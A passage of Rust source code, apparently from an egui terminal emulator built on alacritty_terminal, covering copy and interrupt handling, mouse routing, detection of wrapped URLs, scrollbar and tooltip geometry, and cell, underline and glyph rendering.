    }
}

/// The Ctrl+C verdict (egui folds Ctrl+C into `Event::Copy`): a live
/// selection means COPY — zero bytes reach the app (an interrupt would kill
/// a claude generation mid-stream); no selection means the interrupt chord.
/// Identical on the alt screen (claude): `selection_text` walks the visible
/// grid there, and the alt-exempt output policy keeps the selection alive
/// long enough to be used.
///
/// An EMPTY selection text is no selection: Ctrl+C over a drag across blank
/// cover rows used to wipe the clipboard with "" and never interrupt.
fn ctrl_c_is_copy(backend: &TermBackend) -> bool {
    copyable_selection(backend).is_some()
}

/// R4-F2 predicate: was this Copy/Cut/Paste event synthesized from an AltGr
/// chord? Windows delivers AltGr as Ctrl+Alt (`command` mirrors ctrl in
/// egui), and egui-winit's is_copy/cut/paste_command checks only `command` —
/// it never excludes alt — so AltGr+C/X/V on layouts where those keys
/// compose characters arrives here as a bogus clipboard event with the real
/// character swallowed. Pure so the polarity table is unit-pinned below.
fn altgr_synthesized(m: egui::Modifiers) -> bool {
    m.alt && (m.ctrl || m.command)
}

/// The plain-drag design call, pinned (the "no way to copy text out of
/// claude" fix): under MOUSE_MODE an unshifted primary press is never
/// forwarded at press time — it latches the press cell so a zero-travel
/// click can deliver the press+release pair together at release, while a
/// drag becomes a local selection the app never learns about. Shift keeps
/// the press fully local (nothing is ever forwarded — the WT-convention
/// guaranteed path), and outside MOUSE_MODE nothing is ever forwarded.
fn defer_click(mode: TermMode, shift: bool, cell: GridPoint) -> Option<GridPoint> {
    (mode.intersects(TermMode::MOUSE_MODE) && !shift).then_some(cell)
}

/// Right-click routing (QOL §3.4 + the mouse-first copy path): forwarded to
/// a MOUSE_MODE app only when the user holds no Shift AND no local selection
/// is live — a selection flips the right-click to the context menu (Copy
/// enabled), completing plain-drag → right-click → Copy without a keyboard.
fn rclick_forwards(mode: TermMode, shift: bool, has_selection: bool) -> bool {
    mode.intersects(TermMode::MOUSE_MODE) && !shift && !has_selection
}

/// A resolved, uncovered link sits at `point` (QOL §6.5). The primary-click
/// router consults this at PRESS time, before mouse-report forwarding and
/// the selection machine, so a Ctrl+click on a link is always the link open
/// the hover affordance promised.
fn link_at(
    backend: &TermBackend,
    point: GridPoint,
    regex: &mut RegexSearch,
    cover_line: Option<i32>,
) -> bool {
    regex_match_at(backend, point, regex)
        .filter(|m| !link_covered(backend, m, cover_line))
        .is_some()
}

fn open_link_at(
    backend: &TermBackend,
    point: GridPoint,
    regex: &mut RegexSearch,
    cover_line: Option<i32>,
) {
    if let Some(url) = link_url_at(backend, point, regex, cover_line) {
        let _ = open::that_detached(url);
    }
}

/// The full URL text under `point` (resolved + uncovered), reading the match
/// span straight off the grid — a multi-row (wrapped) match reads its
/// interior rows edge to edge, which is exactly the URL text: the join rule
/// only chains rows whose seam cells are URL characters.
fn link_url_at(
    backend: &TermBackend,
    point: GridPoint,
    regex: &mut RegexSearch,
    cover_line: Option<i32>,
) -> Option<String> {
    let m =
        regex_match_at(backend, point, regex).filter(|m| !link_covered(backend, m, cover_line))?;
    let mut url = String::new();
    for indexed in backend.term.grid().iter_from(*m.start()) {
        // A wide char's spacer cells hold a placeholder ' ': pushing it
        // opened `…/wiki/日 本 語` for a URL with CJK in it.
        if !indexed
            .flags
            .intersects(Flags::WIDE_CHAR_SPACER | Flags::LEADING_WIDE_CHAR_SPACER)
        {
            url.push(indexed.c);
        }
        if indexed.point == *m.end() {
            break;
        }
    }
    // iter_from starts *after* start; prepend the first cell.
    let first = backend.term.grid()[*m.start()].c;
    url.insert(0, first);
    Some(url)
}

fn regex_match_at(backend: &TermBackend, point: GridPoint, regex: &mut RegexSearch) -> Option<Match> {
    // Hard-wrap join first (the "long wrapped URL: no hover, no click" fix):
    // a URL wrapped by the APP — claude's ink TUI repaints each visual row
    // separately, so the rows carry no WRAPLINE flags — is invisible to the
    // grid regex below, which only joins soft-wrapped rows. When the hovered
    // row participates in a join chain the joined-line match wins: over the
    // same rows it can only EXTEND a per-row match (a per-row match is a
    // truncated URL — opening it would be worse than nothing).
    joined_match_at(backend, point)
        .or_else(|| visible_regex_match_iter(backend, regex).find(|m| m.contains(&point)))
}

/// String-side twin of `URL_REGEX` for the joined-line scan (same pattern
/// source, same regex-syntax dialect as alacritty's RegexSearch).
fn url_str_regex() -> &'static regex::Regex {
    static RE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    RE.get_or_init(|| regex::Regex::new(URL_REGEX).expect("static regex"))
}

/// One character of the URL_REGEX charset class — the join heuristic must
/// agree with the regex about what can continue a URL across a row seam.
fn url_char(c: char) -> bool {
    !(c.is_whitespace()
        || c <= '\u{001F}'
        || ('\u{007F}'..='\u{009F}').contains(&c)
        || matches!(c, '<' | '>' | '"' | '{' | '|' | '}' | '^' | '⟨' | '⟩' | '`'))
}

/// Row `a` flows into row `a+1`: a soft wrap (WRAPLINE — what the grid regex
/// already understands) or the CONSERVATIVE hard-wrap heuristic — row `a`
/// ends mid-URL-charset at its last column AND row `a+1` continues in the
/// charset at column 0. Box-drawing seam cells (U+2500–U+257F) never join:
/// they are TUI frame borders, not URL text (they ARE in the regex charset,
/// so without this exclusion two framed rows would fuse).
fn hard_wrap_joins(backend: &TermBackend, a: i32) -> bool {
    let term = &backend.term;
    let grid = term.grid();
    let cols = term.columns();
    let last = &grid[GridLine(a)][GridColumn(cols - 1)];
    if last.flags.contains(Flags::WRAPLINE) {
        return true;
    }
    let first = &grid[GridLine(a + 1)][GridColumn(0)];
    let seam_ok = |c: char| url_char(c) && !('\u{2500}'..='\u{257F}').contains(&c);
    seam_ok(last.c) && seam_ok(first.c)
}

/// Bound on the join walk in each direction (matches the WRAPLINE walk cap
/// in term_backend: ~a 10k-char URL at 160 cols).
const JOIN_CAP: usize = 64;

/// The joined-line match containing `point`, when the hovered row is part of
/// a wrap chain (soft or heuristic-hard). None when the row stands alone —
/// the per-row grid regex path covers that. Match columns map back through
/// the join byte-for-byte, so the returned Match is exact grid points and
/// every downstream surface (underline paint, cover suppression, click
/// consume, URL extraction) works unchanged.
fn joined_match_at(backend: &TermBackend, point: GridPoint) -> Option<Match> {
    let term = &backend.term;
    let grid = term.grid();
    let cols = term.columns();
    let top = -(grid.history_size() as i32);
    let bottom = term.bottommost_line().0;
    if point.line.0 < top || point.line.0 > bottom {
        return None;
    }
    let mut r0 = point.line.0;
    for _ in 0..JOIN_CAP {
        if r0 - 1 < top || !hard_wrap_joins(backend, r0 - 1) {
            break;
        }
        r0 -= 1;
    }
    let mut r1 = point.line.0;
    for _ in 0..JOIN_CAP {
        if r1 + 1 > bottom || !hard_wrap_joins(backend, r1) {
            break;
        }
        r1 += 1;
    }
    if r0 == r1 {
        return None;
    }
    // Joined text + byte-offset → grid-point map.
    let mut text = String::new();
    let mut cells: Vec<(usize, GridPoint)> = Vec::new();
    for r in r0..=r1 {
        let row = &grid[GridLine(r)];
        // Interior rows are full-width by the join rule; the final row stops
        // at its content edge.
        let len = if r == r1 { row.line_length().0.min(cols) } else { cols };
        for c in 0..len {
            let cell = &row[GridColumn(c)];
            if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
                continue;
            }
            cells.push((text.len(), GridPoint::new(GridLine(r), GridColumn(c))));
            text.push(cell.c);
        }
    }
    let hov = cells.iter().find(|(_, p)| *p == point).map(|(o, _)| *o)?;
    for m in url_str_regex().find_iter(&text) {
        if m.start() <= hov && hov < m.end() {
            let start = cells.iter().find(|(o, _)| *o == m.start())?.1;
            let end = cells.iter().rev().find(|(o, _)| *o < m.end())?.1;
            return Some(start..=end);
        }
    }
    None
}

/// From alacritty/src/display/hint.rs: all visible regex matches.
fn visible_regex_match_iter<'a>(
    backend: &'a TermBackend,
    regex: &'a mut RegexSearch,
) -> impl Iterator<Item = Match> + 'a {
    use alacritty_terminal::index::{Column, Direction, Line};

    let term = &backend.term;
    let viewport_start = Line(-(term.grid().display_offset() as i32));
    let viewport_end = viewport_start + term.bottommost_line();
    // Up to one screen ABOVE the viewport too: the continuity fill paints
    // that much scrollback over a bottom-pinned screen, and its rows must
    // highlight search hits and Ctrl+click links like any other row.
    let history_top = Line(-(term.grid().history_size() as i32));
    let scan_top = (viewport_start - term.screen_lines() as i32).max(history_top);
    let mut start = term.line_search_left(GridPoint::new(scan_top, Column(0)));
    let mut end = term.line_search_right(GridPoint::new(viewport_end, Column(0)));
    start.line = start.line.max(scan_top - 100);
    end.line = end.line.min(viewport_end + 100);

    RegexIter::new(start, end, Direction::Right, term, regex)
        .skip_while(move |rm| rm.end().line < scan_top)
        .take_while(move |rm| rm.start().line <= viewport_end)
}

/// A continuity-fill row whose top sits at `row_top` is drawn only when it
/// fits WHOLE under the grid's top edge (half a pixel of rounding slack).
fn fill_row_fits(row_top: f32, grid_top: f32) -> bool {
    row_top >= grid_top - 0.5
}

/// A coalesced horizontal fill run (T3): consecutive same-color cells on a line
/// become one rectangle.
struct Run {
    y0: f32,
    y1: f32,
    x0: f32,
    x1: f32,
    color: Color32,
}

fn flush_run(run: &mut Option<Run>, out: &mut Vec<Shape>) {
    if let Some(r) = run.take() {
        out.push(Shape::Rect(RectShape::filled(
            Rect::from_min_max(Pos2::new(r.x0, r.y0), Pos2::new(r.x1, r.y1)),
            CornerRadius::ZERO,
            r.color,
        )));
    }
}

/// Extend `run` if it continues the same color at the same y and x; else flush
/// and begin a new one.
fn push_cell_run(
    run: &mut Option<Run>,
    out: &mut Vec<Shape>,
    x0: f32,
    x1: f32,
    y0: f32,
    y1: f32,
    color: Color32,
) {
    match run {
        Some(r) if r.color == color && (r.y0 - y0).abs() < 0.01 && (r.x1 - x0).abs() < 0.01 => {
            r.x1 = x1;
        }
        _ => {
            flush_run(run, out);
            *run = Some(Run {
                y0,
                y1,
                x0,
                x1,
                color,
            });
        }
    }
}

/// Floating-scrollbar geometry, shared by render and the thumb hit-test so
/// what you see is exactly what you can grab (UX MEDIUM-7). None when there
/// is no scrollback (no thumb is drawn).
struct ScrollbarGeom {
    track_top: f32,
    /// Track pixels the thumb can travel (track height − thumb height).
    scrollable: f32,
    thumb_h: f32,
    history: usize,
}

impl ScrollbarGeom {
    fn compute(backend: &TermBackend, grid_rect: Rect) -> Option<Self> {
        let history = backend.term.grid().history_size();
        if history == 0 {
            return None;
        }
        let rows = backend.size.rows.max(1) as usize;
        let total = (history + rows) as f32;
        let track_h = grid_rect.height();
        // Never taller than the track (a tiny pane used to get a 24px thumb
        // in a shorter track, overflowing it).
        let thumb_h = (track_h * rows as f32 / total).max(24.0).min(track_h);
        Some(Self {
            track_top: grid_rect.min.y,
            scrollable: (track_h - thumb_h).max(0.0),
            thumb_h,
            history,
        })
    }

    /// Thumb rect for the current display offset. `w` = visual width.
    ///
    /// Centred in the right PADDING lane (`PAD_R` exists for exactly this):
    /// the thumb used to sit inside the character grid's last pixels, over
    /// the final column's glyphs whenever a line ran full width.
    fn thumb(&self, grid_rect: Rect, display_offset: usize, w: f32) -> Rect {
        let frac_from_top = 1.0 - (display_offset as f32 / self.history as f32);
        let top = self.track_top + self.scrollable * frac_from_top;
        let cx = grid_rect.max.x + PAD_R / 2.0;
        Rect::from_min_max(
            Pos2::new(cx - w / 2.0, top),
            Pos2::new(cx + w / 2.0, top + self.thumb_h),
        )
    }

    /// Display offset for a thumb-top y (inverse of `thumb`), clamped.
    fn offset_for_thumb_top(&self, y: f32) -> i32 {
        if self.scrollable <= 0.0 {
            return 0;
        }
        let frac_from_top = ((y - self.track_top) / self.scrollable).clamp(0.0, 1.0);
        ((1.0 - frac_from_top) * self.history as f32).round() as i32
    }
}

/// Scrollbar thumb widths: at rest, and while the pointer is near / dragging.
const THUMB_W_REST: f32 = 4.0;
const THUMB_W_HOT: f32 = 6.0;

/// Seconds the thumb stays visible after a scroll with the pointer away.
const SCROLLBAR_LINGER: f64 = 1.2;

/// S5: whether the scrollbar thumb shows — the pointer over the terminal,
/// a live drag, or a scroll within `SCROLLBAR_LINGER`. Never at rest.
fn scrollbar_shown(over: bool, dragging: bool, since_scroll: f64) -> bool {
    over || dragging || since_scroll < SCROLLBAR_LINGER
}

/// The pointer x-lane owned by the scrollbar: the padding lane the thumb
/// lives in plus a little grid-side slack (a 6px target is too thin to
/// hit reliably on its own).
fn in_scrollbar_lane(grid_rect: Rect, pos: Pos2) -> bool {
    pos.x >= grid_rect.max.x - 10.0
        && pos.x <= grid_rect.max.x + PAD_R
        && grid_rect.y_range().contains(pos.y)
}

/// Hover dwell before a toolbar button's tooltip shows (seconds).
const TIP_DWELL: f64 = 0.3;
/// How long a copy button's tooltip reads "Copied" after the click.
const COPIED_FOR: f64 = 1.0;
const TIP_H: f32 = 20.0;

/// Tooltip under its button, clamped inside the grid horizontally — and
/// flipped ABOVE the button when there's no room below (a toolbar docked at
/// the view's bottom used to push its tooltip off the clip, invisible).
fn tooltip_rect(btn: Rect, w: f32, grid_rect: Rect) -> Rect {
    let x = (btn.center().x - w / 2.0)
        .min(grid_rect.max.x - w - 4.0)
        .max(grid_rect.min.x + 4.0);
    let below = btn.max.y + 6.0;
    let y = if below + TIP_H > grid_rect.max.y {
        btn.min.y - 6.0 - TIP_H
    } else {
        below
    };
    Rect::from_min_size(Pos2::new(x, y), Vec2::new(w, TIP_H))
}

/// Jump pill content placement: (chevron centre x, label left x), the
/// chevron + gap + label group centred in the pill.
fn pill_content_x(pill: Rect, label_w: f32) -> (f32, f32) {
    const CHEV_W: f32 = 8.0;
    const CHEV_GAP: f32 = 7.0;
    let left = pill.center().x - (CHEV_W + CHEV_GAP + label_w) / 2.0;
    (left + CHEV_W / 2.0, left + CHEV_W + CHEV_GAP)
}

fn jump_pill_rect(grid_rect: Rect) -> Rect {
    let w = 132.0;
    let h = 24.0;
    let cx = grid_rect.center().x;
    let bottom = grid_rect.max.y - 12.0;
    Rect::from_min_max(
        Pos2::new(cx - w / 2.0, bottom - h),
        Pos2::new(cx + w / 2.0, bottom),
    )
}

/// One cell's (glyph colour, fill colour), shared by the live-screen pass
/// and the continuity-fill pass so a row never changes look when it
/// scrolls from one into the other.
///
/// Faint (SGR 2) is the DIM flag ALONE. alacritty's `Flags::DIM_BOLD` is
/// the two-bit mask DIM|BOLD, so testing `intersects(DIM | DIM_BOLD)`
/// matched every BOLD cell too: bold text rendered at 66% instead of
/// popping — headings in cargo/git/man/claude output read fainter than the
/// plain text around them.
fn cell_colors(
    theme: &super::theme::TerminalTheme,
    fg: Color,
    bg: Color,
    flags: Flags,
) -> (Color32, Color32) {
    let fg = if flags.contains(Flags::BOLD) {
        theme.bold_variant(fg)
    } else {
        fg
    };
    let mut fg = theme.get_color(fg);
    let mut bg = theme.get_bg_color(bg);
    if flags.contains(Flags::DIM) {
        fg = fg.linear_multiply(0.66);
    }
    // Reverse video swaps fg/bg. Selection is a separate translucent layer.
    if flags.contains(Flags::INVERSE) {
        std::mem::swap(&mut fg, &mut bg);
    }
    (fg, bg)
}

/// The underline style a cell asks for (SGR 4, 4:2–4:5, 21). They are
/// exclusive in practice (each SGR replaces the others); the order here
/// only decides a malformed mix.
#[derive(Clone, Copy, Debug, PartialEq)]
enum UnderlineStyle {
    Single,
    Double,
    Curl,
    Dotted,
    Dashed,
}

fn underline_style(flags: Flags) -> Option<UnderlineStyle> {
    if flags.contains(Flags::UNDERCURL) {
        Some(UnderlineStyle::Curl)
    } else if flags.contains(Flags::DOUBLE_UNDERLINE) {
        Some(UnderlineStyle::Double)
    } else if flags.contains(Flags::DOTTED_UNDERLINE) {
        Some(UnderlineStyle::Dotted)
    } else if flags.contains(Flags::DASHED_UNDERLINE) {
        Some(UnderlineStyle::Dashed)
    } else if flags.contains(Flags::UNDERLINE) {
        Some(UnderlineStyle::Single)
    } else {
        None
    }
}

/// The ink of one cell — underline family, strikeout, glyph — for both
/// grid passes. Holds the shape buckets for the frame.
struct InkPass<'a> {
    painter: &'a egui::Painter,
    theme: &'a super::theme::TerminalTheme,
    glyphs: &'a mut GlyphCache,
    deco: &'a mut Vec<Shape>,
    text: &'a mut Vec<Shape>,
    cell_w: f32,
    cell_h: f32,
    /// Decoration line thickness, whole physical pixels.
    line_w: f32,
    ppp: f32,
}

impl InkPass<'_> {
    fn px(&self, v: f32) -> f32 {
        (v * self.ppp).round() / self.ppp
    }

    /// `glyph_fg` is the resolved glyph colour (already cursor-inverted);
    /// `link` = this cell is part of the Ctrl+hovered link.
    fn cell(
        &mut self,
        cell: &alacritty_terminal::term::cell::Cell,
        x: f32,
        x_next: f32,
        y: f32,
        glyph_fg: Color32,
        link: bool,
    ) {
        let flags = cell.flags;
        // SGR 8 conceal: background/selection/cursor still render (the
        // caller), the glyph and its decorations never do. Load-bearing for
        // the seam sentinel, whose concealed bytes a raw-tail replay can
        // deliver to the client parser verbatim.
        if flags.contains(Flags::HIDDEN) {
            return;
        }
        // Underlines as crisp filled rects (T7). The Ctrl+hover link
        // underline is a plain ACCENT line: on text the app already
        // underlined (cargo, gh, claude links) a same-colour underline
        // showed no change at all.
        let style = if link {
            Some(UnderlineStyle::Single)
        } else {
            underline_style(flags)
        };
        if let Some(style) = style {
            let color = if link {
                ACCENT
            } else {
                // SGR 58 underline colour (neovim/helix diagnostics paint
                // red/yellow curls under normal-coloured text).
                match cell.underline_color() {
                    Some(c) if flags.contains(Flags::DIM) => {
                        self.theme.get_color(c).linear_multiply(0.66)
                    }
                    Some(c) => self.theme.get_color(c),
                    None => glyph_fg,
                }
            };
            self.underline(style, x, x_next, y, color);
        }
        if flags.contains(Flags::STRIKEOUT) {
            let sy = self.px(y + self.cell_h * 0.55);
            self.deco.push(Shape::Rect(RectShape::filled(
                Rect::from_min_max(Pos2::new(x, sy), Pos2::new(x_next, sy + self.line_w)),
                CornerRadius::ZERO,
                glyph_fg,
            )));
        }

        // Glyph via the per-glyph galley cache (left-aligned at cell origin).
        // Combining marks ride in `zerowidth` and are laid out WITH the base
        // char — they used to be dropped, so `e` + U+0301 rendered as `e`.
        let ch = cell.c;
        let marks = cell
            .zerowidth()
            .filter(|m| m.iter().any(|c| super::glyph_cache::drawable_mark(*c)));
        if (ch == ' ' || ch == '\t' || ch == '\0') && marks.is_none() {
            return;
        }
        let key = GlyphKey {
            ch: if ch == '\t' || ch == '\0' { ' ' } else { ch },
            bold: flags.contains(Flags::BOLD),
            italic: flags.contains(Flags::ITALIC),
        };
        let glyphs = &mut *self.glyphs;
        let galley = match marks {
            Some(m) => match glyphs.cached_cluster(key, m) {
                Some(g) => g,
                None => self.painter.fonts_mut(|f| glyphs.get_cluster(f, key, m)),
            },
            None => match glyphs.cached(key) {
                Some(g) => g,
                None => self.painter.fonts_mut(|f| glyphs.get(f, key)),
            },
        };
        self.text.push(Shape::galley(Pos2::new(x, y), galley, glyph_fg));
    }

    fn underline(&mut self, style: UnderlineStyle, x: f32, x_next: f32, y: f32, color: Color32) {
        let lw = self.line_w;
        let uy = self.px(y + self.cell_h - lw - 1.0);
        let rect = |x0: f32, y0: f32, x1: f32| {
            Shape::Rect(RectShape::filled(
                Rect::from_min_max(Pos2::new(x0, y0), Pos2::new(x1, y0 + lw)),
                CornerRadius::ZERO,
                color,
            ))
        };
        match style {
            UnderlineStyle::Single => self.deco.push(rect(x, uy, x_next)),
            UnderlineStyle::Double => {
                self.deco.push(rect(x, uy, x_next));
                self.deco.push(rect(x, self.px(uy - 2.0 * lw), x_next));
            }
            UnderlineStyle::Dotted => {
                // Square dots one line-width wide, one gap apart.
                let mut dx = x;
                while dx + lw <= x_next + 0.01 {
                    self.deco.push(rect(dx, uy, self.px(dx + lw)));
                    dx = self.px(dx + 2.0 * lw);
                }
            }
            UnderlineStyle::Dashed => {
                // One dash per column, centred, 60% of the cell wide.
                let mut cx = x;
                while cx + 0.5 < x_next {
                    let w = self.cell_w.min(x_next - cx);
                    self.deco
                        .push(rect(self.px(cx + w * 0.2), uy, self.px(cx + w * 0.8)));
                    cx += self.cell_w;
                }
            }
            UnderlineStyle::Curl => {
                // One wave per column, starting and ending on the mid line so
                // neighbouring cells join into one continuous curl.
                let amp = lw.max(1.0) * 1.5;
                let mid = uy + lw / 2.0 - amp / 2.0;
                let mut cx = x;
                while cx + 0.5 < x_next {
                    let w = self.cell_w.min(x_next - cx);
                    self.deco.push(Shape::line(
                        vec![
                            Pos2::new(cx, mid),
                            Pos2::new(cx + w * 0.25, mid - amp),
                            Pos2::new(cx + w * 0.75, mid + amp),
                            Pos2::new(cx + w, mid),
                        ],
                        Stroke::new(lw, color),
                    ));
                    cx += self.cell_w;
                }
            }
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn render(
    painter: &egui::Painter,
    content_rect: Rect,
    grid_rect: Rect,
    backend: &mut TermBackend,
    font: FontId,
    hovered_link: Option<Match>,
    glyphs: &mut GlyphCache,
    scratch: &mut RenderScratch,
    ppp: f32,
    focused: bool,
    widget_id: egui::Id,
    search_matches: &[Match],
    current_match: Option<Match>,
    blocks: Option<&BlockViewCtx<'_>>,
    chrome: Option<&HoveredBlock>,
    vs: &mut ViewState,
    cover_line: Option<i32>,
    shift_moving: bool,
) -> Option<Rect> {
    let px = |v: f32| (v * ppp).round() / ppp;
    let cell_w = backend.size.cell_width;
    let cell_h = backend.size.cell_height;
    let global_bg = backend.theme.background;
    // Whole PHYSICAL pixels: a 1pt line at 125%/150% scaling straddled
    // pixel rows and smeared.
    let line_w = ((font.size / 12.0).round().max(1.0) * ppp).round().max(1.0) / ppp;
    // Beam / underline cursor thickness: 2pt as whole device pixels. It was
    // `px(edge + 2.0)` — at 125% that is an exact half pixel (2.5), so the
    // bar flipped between 2 and 3 px from column to column as you typed.
    let bar_w = (2.0 * ppp).round().max(1.0) / ppp;
    // Glyphs are placed from the (possibly shifted) content rect; while a
    // drag-resize outruns the committed grid, rows can overflow the padded
    // rect, so scissor everything to it (chrome all lies inside it too).
    // With blocks active the clip widens LEFT into the padding so the
    // failure gutter can live there without touching column-0 glyphs.
    let clip = if blocks.is_some() {
        Rect::from_min_max(
            Pos2::new(grid_rect.min.x - PAD_L + 3.0, grid_rect.min.y),
            grid_rect.max,
        )
    } else {
        grid_rect
    };
    // The scrollbar lives in the right padding lane, outside the grid clip.
    let lane_painter = painter.with_clip_rect(Rect::from_min_max(
        clip.min,
        Pos2::new(grid_rect.max.x + PAD_R, clip.max.y),
    ));
    let painter = painter.with_clip_rect(clip);
    let painter = &painter;
    let ctx = painter.ctx().clone();
    // Once per frame, before any lookup: drop galleys laid out into a font
    // atlas egui has since thrown away (see GlyphCache::validate).
    painter.fonts_mut(|f| glyphs.validate(f));
    // Hover chrome fade-in (tint + toolbar): 0→1 over 120ms when the chrome
    // APPEARS; block-to-block moves keep it fully shown (no per-block
    // flicker). It used to pop in at full strength on the first hover pixel.
    let hover_a = {
        let id = widget_id.with("blk_hover");
        if chrome.is_some() {
            if !vs.hover_shown {
                ctx.animate_value_with_time(id, 0.0, 0.0); // snap to hidden
            }
            vs.hover_shown = true;
            ctx.animate_value_with_time(id, 1.0, HOVER_T)
        } else {
            vs.hover_shown = false;
            0.0
        }
    };
    let origin = Pos2::new(px(content_rect.min.x), px(content_rect.min.y));
    // Persistent scratch buckets (capacity survives across frames; every
    // bucket is drained into the painter below, so they arrive empty).
    let RenderScratch {
        bg: bg_shapes,
        sel: sel_shapes,
        search: search_shapes,
        deco: deco_shapes,
        cursor: cursor_shapes,
        text: text_shapes,
        // Exit chips are SIGNAL chrome: kept out of the grid-content vecs and
        // painted after the presentational covers so a permanent history
        // cover on a failed command's row can never eat the chip (UX HIGH-2).
        chips: chip_shapes,
    } = scratch;
    let mut ink = InkPass {
        painter,
        theme: &backend.theme,
        glyphs,
        deco: deco_shapes,
        text: text_shapes,
        cell_w,
        cell_h,
        line_w,
        ppp,
    };

    // Per-line bucketing of the visible search matches (UX MEDIUM-4): the
    // per-cell highlight check must cost O(matches on that line), not
    // O(all visible matches) — a dense one/two-char query on a large grid
    // otherwise runs millions of range-compares per frame while a Working
    // terminal streams. The key set doubles as the cover/armed-cover
    // suppression line set (selection/search always win over covers).
    let mut search_by_line: std::collections::HashMap<i32, Vec<&Match>> =
        std::collections::HashMap::new();
    for m in search_matches {
        for l in m.start().line.0..=m.end().line.0 {
            search_by_line.entry(l).or_default().push(m);
        }
    }

    // Continuity fill: draw scrollback rows into the space the shifted content
    // vacated above the live screen (see content_y_offset). These rows are
    // selectable (selection_point maps negative y into history), so the
    // selection overlay applies here too; search/cursor never do.
    {
        let fill_selection = backend
            .term
            .selection
            .as_ref()
            .and_then(|s| s.to_range(&backend.term));
        let grid = backend.term.grid();
        let history = grid.history_size() as i32;
        let offset = grid.display_offset() as i32;
        let mut i = 1i32;
        // WHOLE rows only: bottom-pinning parks the sub-cell remainder at
        // the top, and the partial row that used to be drawn there was
        // clipped mid-glyph — a line of decapitated letters along the top
        // edge of every pinned terminal. The remainder stays plain padding.
        while fill_row_fits(origin.y - cell_h * i as f32, grid_rect.min.y) {
            let line_idx = -offset - i;
            if line_idx < -history {
                break;
            }
            let y = px(origin.y - cell_h * i as f32);
            let row = &grid[GridLine(line_idx)];
            let len = row.line_length().0.min(backend.size.cols as usize);
            for c in 0..len {
                let cell = &row[GridColumn(c)];
                if cell.flags.contains(Flags::WIDE_CHAR_SPACER) {
                    continue;
                }
                let w = if cell.flags.contains(Flags::WIDE_CHAR) { 2.0 } else { 1.0 };
                let x = px(origin.x + cell_w * c as f32);
                let x_next = px(origin.x + cell_w * (c as f32 + w));
                let (fg, bg) = cell_colors(&backend.theme, cell.fg, cell.bg, cell.flags);
                if bg != global_bg {
                    bg_shapes.push(Shape::Rect(RectShape::filled(
                        Rect::from_min_max(Pos2::new(x, y), Pos2::new(x_next, px(y + cell_h))),
                        CornerRadius::ZERO,
                        bg,
                    )));
                }
                // Search hits (V4) in the fill rows too — they used to show
                // only once scrolled into the live screen.
                let mut fg = fg;
                if let Some(ms) = search_by_line.get(&line_idx) {
                    let p = GridPoint::new(GridLine(line_idx), GridColumn(c));
                    let cur = current_match.as_ref().is_some_and(|m| m.contains(&p));
                    if cur || ms.iter().any(|m| m.contains(&p)) {
                        fg = search_glyph(fg, true);
                        search_shapes.push(Shape::Rect(RectShape::filled(
                            Rect::from_min_max(Pos2::new(x, y), Pos2::new(x_next, px(y + cell_h))),
                            CornerRadius::ZERO,
                            if cur { SEARCH_CURRENT } else { SEARCH_HL },
                        )));
                    }
                }
                // Same ink as the main pass (underlines, strikeout,
                // combining marks, conceal) — the fill used to draw bare
                // glyphs, so an underline vanished as its row scrolled up
                // into the fill.
                let on_link = hovered_link.as_ref().is_some_and(|m| {
                    m.contains(&GridPoint::new(GridLine(line_idx), GridColumn(c)))
                });
                ink.cell(cell, x, x_next, y, fg, on_link);
            }
            // Selection tint, FULL-WIDTH like the main pass (F5a): the old
            // per-cell tint was clipped to line_length, so the same selection
            // changed silhouette (text-width staircase) the moment its rows
            // crossed from the live grid into the fill region.
            if let Some(r) = fill_selection {
                if line_idx >= r.start.line.0 && line_idx <= r.end.line.0 {
                    let cols = backend.size.cols as f32;
                    let c0 = if line_idx == r.start.line.0 {
                        r.start.column.0 as f32
                    } else {
                        0.0
                    };
                    let c1 = if line_idx == r.end.line.0 {
                        (r.end.column.0 + 1) as f32
                    } else {
                        cols
                    };
                    let x0 = px(origin.x + cell_w * c0);
                    let x1 = px(origin.x + cell_w * c1);
                    if x1 > x0 {
                        sel_shapes.push(Shape::Rect(RectShape::filled(
                            Rect::from_min_max(Pos2::new(x0, y), Pos2::new(x1, px(y + cell_h))),
                            CornerRadius::ZERO,
                            SEL_OVERLAY,
                        )));
                    }
                }
            }
            i += 1;
        }
    }

    let content = backend.term.renderable_content();
    let display_offset = content.display_offset;
    let cursor = content.cursor;
    let selection = content.selection;
    let cursor_visible = cursor.shape != CursorShape::Hidden;

    let mut bg_run: Option<Run> = None;
    let mut sel_run: Option<Run> = None;
    let mut search_run: Option<Run> = None;

    for indexed in content.display_iter {
        let point = indexed.point;
        let flags = indexed.flags;
        if flags.contains(Flags::WIDE_CHAR_SPACER) {
            continue;
        }
        let is_wide = flags.contains(Flags::WIDE_CHAR);
        let width = if is_wide { 2 } else { 1 };

        let col = point.column.0 as f32;
        let line = (point.line.0 + display_offset as i32) as f32;
        let x = px(origin.x + cell_w * col);
        let x_next = px(origin.x + cell_w * (col + width as f32));
        let y = px(origin.y + cell_h * line);
        let y_next = px(y + cell_h);
        if y_next < grid_rect.min.y || y > grid_rect.max.y {
            continue;
        }

        let (fg, bg) = cell_colors(&backend.theme, indexed.fg, indexed.bg, flags);

        // Background fill run (skip the default background — the card shows).
        if bg != global_bg {
            push_cell_run(&mut bg_run, bg_shapes, x, x_next, y, y_next, bg);
        } else {
            flush_run(&mut bg_run, bg_shapes);
        }

        // Selection overlay run.
        if selection.is_some_and(|r| r.contains(point)) {
            push_cell_run(&mut sel_run, sel_shapes, x, x_next, y, y_next, SEL_OVERLAY);
        } else {
            flush_run(&mut sel_run, sel_shapes);
        }

        // Search highlight run (V4): current match is stronger. Per-line
        // buckets keep this O(matches on this line) per cell (UX MEDIUM-4).
        let mut search_hit = false;
        if !search_matches.is_empty() {
            let cur = current_match.as_ref().is_some_and(|m| m.contains(&point));
            let hit = cur
                || search_by_line
                    .get(&point.line.0)
                    .is_some_and(|ms| ms.iter().any(|m| m.contains(&point)));
            if hit {
                search_hit = true;
                let col = if cur { SEARCH_CURRENT } else { SEARCH_HL };
                push_cell_run(&mut search_run, search_shapes, x, x_next, y, y_next, col);
            } else {
                flush_run(&mut search_run, search_shapes);
            }
        }

        // Cursor.
        let is_cursor = cursor_visible && point == cursor.point;
        let mut glyph_fg = search_glyph(fg, search_hit);
        if is_cursor {
            let cur_col = backend.theme.get_color(Color::Named(NamedColor::Cursor));
            // Glide the cursor rect toward its target cell (V6) — or snap
            // (see `cursor_glides`). Own state, not egui's animation
